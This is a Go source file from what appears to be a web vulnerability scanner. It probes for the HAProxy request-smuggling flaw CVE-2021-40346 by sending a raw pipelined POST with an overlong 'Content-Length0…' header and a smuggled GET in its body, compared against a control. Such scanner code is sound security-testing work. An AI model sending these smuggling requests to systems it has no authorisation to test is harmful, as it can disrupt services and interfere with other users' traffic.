package web

import (
	"bytes"
	"context"
	"net/http"
	"net/url"
	"strconv"
	"strings"
	"time"

	"github.com/adcaudill/yawast2/internal/engine"
	"github.com/adcaudill/yawast2/internal/httpx"
	"github.com/adcaudill/yawast2/internal/inject"
	"github.com/adcaudill/yawast2/pkg/finding"
)

// Header name lengths for smuggleOverflow: HAProxy 2.0 to 2.0.24 (and 2.2,
// 2.3, 2.4 before their fixes) kept a header name's length in eight bits of
// HTX, so a longer name overflows into its value's length (CVE-2021-40346).
const (
	overflowNameLen = 270 // 0x10E: the name read as "Content-Length", the value as empty
	controlNameLen  = 250 // fits: an unknown header, framed as sent
)

// smuggleCL0Wait bounds the wait for both answers on the connection.
const smuggleCL0Wait = 10 * time.Second

// smuggleOverflow tries CVE-2021-40346 at path, at the dangerous level: it
// leaves a request on the connection between front end and back end. A
// POST carries a header named "Content-Length0" and letters, 270
// characters long, then its real Content-Length; its body is a GET for a
// marker path ending with Connection: close. A vulnerable HAProxy forwards
// the body but sends the back end a Content-Length of 0, so the back end
// answers the POST, then the smuggled GET, and closes the connection: the
// next request on the client's connection, a GET for path, gets the marker
// path's answer. Nothing stays on the back end's connection for anyone
// else. The control is the same with a 250-character name, which doesn't
// overflow: its follow-up must get path's own answer. Both answers are
// told apart by fetching them first.
func smuggleOverflow(ctx context.Context, env *engine.Env, path string) *finding.Finding {
	marker := "/yw-" + strings.ToLower(inject.Letters(12))
	base := env.Target.Scheme + "://" + env.Target.Host
	own, err := env.HTTP.Get(ctx, base+path)
	if err != nil {
		return nil
	}
	other, err := env.HTTP.Get(ctx, base+marker)
	if err != nil || !distinct(own, other) {
		return nil // the two answers can't be told apart
	}
	send := func(nameLen int) *httpx.Exchange {
		smuggled := "GET " + marker + " HTTP/1.1\r\nHost: " + env.Target.Host + "\r\nConnection: close\r\n\r\n"
		name := "Content-Length0" + strings.Repeat("a", nameLen-len("Content-Length0"))
		var b strings.Builder
		b.WriteString("POST " + path + " HTTP/1.1\r\n")
		b.WriteString("Host: " + env.Target.Host + "\r\n")
		b.WriteString("User-Agent: " + env.HTTP.UserAgent() + "\r\n")
		b.WriteString(name + ":\r\n")
		b.WriteString("Content-Length: " + strconv.Itoa(len(smuggled)) + "\r\n\r\n")
		b.WriteString(smuggled)
		b.WriteString("GET " + path + " HTTP/1.1\r\nHost: " + env.Target.Host + "\r\nUser-Agent: " + env.HTTP.UserAgent() +
			"\r\nConnection: close\r\n\r\n")
		u := &url.URL{Scheme: env.Target.Scheme, Host: env.Target.Host, Path: path}
		post := &http.Request{Method: http.MethodPost, URL: u, Proto: "HTTP/1.1", ProtoMajor: 1, ProtoMinor: 1,
			Header: http.Header{name: {""}, "Content-Length": {strconv.Itoa(len(smuggled))}}}
		get := &http.Request{Method: http.MethodGet, URL: u, Proto: "HTTP/1.1", ProtoMajor: 1, ProtoMinor: 1, Header: http.Header{}}
		exs, _ := env.HTTP.SendRawPipeline(ctx, env.Target, []byte(b.String()), []*http.Request{post, get}, smuggleCL0Wait)
		env.Log.Debug("smuggling overflow probe", "path", path, "name_length", nameLen, "answers", len(exs))
		if len(exs) < 2 {
			return nil // refused (the fix answers 400 and closes)
		}
		exs[1].RequestBody = []byte(b.String())
		return exs[1]
	}
	ctl := send(controlNameLen)
	if ctl == nil || !same(ctl, own) || same(ctl, other) {
		return nil
	}
	ex := send(overflowNameLen)
	if ex == nil || !same(ex, other) || same(ex, own) {
		return nil
	}
	ev := ex.Evidence()
	ev.Payload = "POST " + path + " with a header named Content-Length0aaa… (" + strconv.Itoa(overflowNameLen) +
		" characters) and a body holding GET " + marker + "; then GET " + path
	ev.Related = append(ev.Related, ctl.Exchange("The control: a "+strconv.Itoa(controlNameLen)+
		"-character name, the follow-up answered as "+path))
	ev.Data = map[string]string{"type": "CL.0", "technique": "a header name's length overflowing (CVE-2021-40346, HAProxy)",
		"cve": "CVE-2021-40346 (HAProxy 2.0 before 2.0.25, 2.2 before 2.2.17, 2.3 before 2.3.14, 2.4 before 2.4.4)",
		"shown": "the request after the POST, a GET for " + path + ", got the answer to the GET for " + marker +
			" smuggled in the POST's body: the front end forwarded the body, and the back end read it as the next request",
		"left": "the smuggled request closed the back end's connection, so nothing was left on it for another visitor"}
	return &finding.Finding{RuleID: ruleSmuggling, Confidence: finding.ConfidenceCertain,
		Location: finding.Location{URL: base + path, Method: http.MethodPost, Parameter: "Content-Length", ParameterIn: string(inject.LocHeader)},
		Evidence: ev}
}

// distinct reports whether a and b can be told apart: their statuses or
// their bodies differ.
func distinct(a, b *httpx.Exchange) bool {
	return a.Response.StatusCode != b.Response.StatusCode || !bytes.Equal(a.Body, b.Body)
}

// same reports whether got is ref's answer: its status, and its body where
// ref's statuses don't already tell them apart.
func same(got, ref *httpx.Exchange) bool {
	return got.Response.StatusCode == ref.Response.StatusCode && bytes.Equal(got.Body, ref.Body)
}
